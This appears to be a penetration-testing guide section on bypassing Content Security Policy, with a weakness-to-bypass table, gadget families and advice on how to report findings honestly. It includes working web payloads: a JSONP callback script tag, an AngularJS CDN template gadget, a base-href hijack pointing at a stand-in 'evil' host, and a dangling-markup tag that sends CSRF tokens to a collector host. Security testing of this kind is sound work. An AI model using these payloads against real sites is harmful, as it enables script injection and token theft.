# 04 · CSP bypass

Read the policy that applies to the vulnerable page. Check both the header AND
`<meta http-equiv>`, and note whether there are multiple policies (all are enforced).
`Content-Security-Policy-Report-Only` does NOT block anything: XSS works, so mention it in
the report.

## Triage the policy
| weakness | bypass |
|---|---|
| no `script-src` and no `default-src` | no restriction on scripts |
| `'unsafe-inline'` without nonce/hash | inline payloads work (a nonce or hash present makes browsers ignore unsafe-inline) |
| `'unsafe-eval'` | eval-based gadgets, AngularJS/Vue template gadgets |
| wildcard / broad hosts (`https:`, `*.cloudfront.net`, `*.amazonaws.com`, `*.googleusercontent.com`) | host your script on that shared platform |
| allow-listed CDN (`cdnjs`, `jsdelivr`, `unpkg`, `ajax.googleapis.com`) | load an old AngularJS / Vue / prototype.js from the CDN and use it as a script gadget |
| allow-listed host with **JSONP** endpoint | `<script src="https://allowed/jsonp?callback=alert(document.domain)//">` |
| allow-listed host with user uploads (`'self'` + upload feature) | upload a `.js` file (or a JS-polyglot image) to the same origin and `<script src=/uploads/x.js>` |
| missing `base-uri` | `<base href="https://evil/">` hijacks relative script srcs (works even with nonces if the scripts are relative and load after your injection) |
| missing `object-src` (and no `default-src`) | `<object data=...>` / `<embed>` legacy vectors (mostly dead in modern Chrome) |
| `'strict-dynamic'` | any script you get a nonced script to create runs: look for gadgets that build `<script>` from DOM data (script loaders reading `data-*` attributes, jQuery `$.getScript`, require.js `data-main`) |
| nonce-based | nonce reuse/static nonces (same nonce across responses), a nonce leaked in an attribute you can read via CSS or dangling markup, cached pages with a fixed nonce, injection *inside* a nonced script |
| hash-based | gadgets inside allowed scripts; DOM XSS that writes into sinks not covered by CSP (e.g. `location = javascript:` is blocked by CSP, but HTML injection for phishing/dangling markup is not) |
| `script-src 'self'` with an XSS-able JSON/JSONP-ish endpoint returning attacker-controlled text as `text/javascript` or without nosniff | `<script src="/api/endpoint?callback=alert">` |

## Known gadget families
- **AngularJS from an allowed CDN** with `ng-app` (works with `'unsafe-eval'`, or use
  ng-csp-compatible payloads): `<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"></script><div ng-app>{{$on.constructor('alert(document.domain)')()}}</div>`.
  Without unsafe-eval, use ng-csp-mode payloads from the PortSwigger cheat sheet (e.g.
  orderBy/`$event` gadgets).
- **Google JSONP-like endpoints** historically usable when `*.google.com` is allowed
  (e.g. `accounts.google.com/o/oauth2/revoke?callback=`). Verify they still respond
  before relying on them.
- **Script gadgets in the target's own libraries** (Lekies et al., "Code-Reuse Attacks for
  the Web"): Knockout `data-bind`, Ember, Polymer, Vue `v-*`, Alpine `x-init`, htmx `hx-*`,
  Bootstrap `data-*` options (old versions: `data-template`, `data-content` with html:true),
  jQuery Mobile, RequireJS `data-main`, Dojo `data-dojo-props`. If the library is loaded and
  you can inject plain HTML attributes, these attributes execute JS without an inline `<script>`.
- **Iframes**: `srcdoc` inherits the parent CSP. A same-origin page *without* CSP (a 404 page,
  a static file, an old endpoint) loaded in an iframe → `frames[0].eval(...)`-style or
  `location` tricks. Look for CSP missing on some paths: CSP is often set only on main routes.
- **Dangling markup when script is fully blocked**: `<img src='https://collector/?` swallows
  the following HTML (CSRF tokens) until the next `'`. Note Chrome blocks dangling markup
  containing `<` and newlines in URLs; `<base target>`, `<meta>`, form injection and
  `<textarea>` tricks still work in many cases. It's not XSS, but it is a reportable token
  leak or a chain step.

## Report framing
If the CSP blocks execution and you found HTML injection, report it as HTML injection with
the concrete CSP-compatible impact (phishing form, dangling-markup token theft). Don't
claim XSS unless script runs. If the CSP is report-only or bypassable, say exactly why.
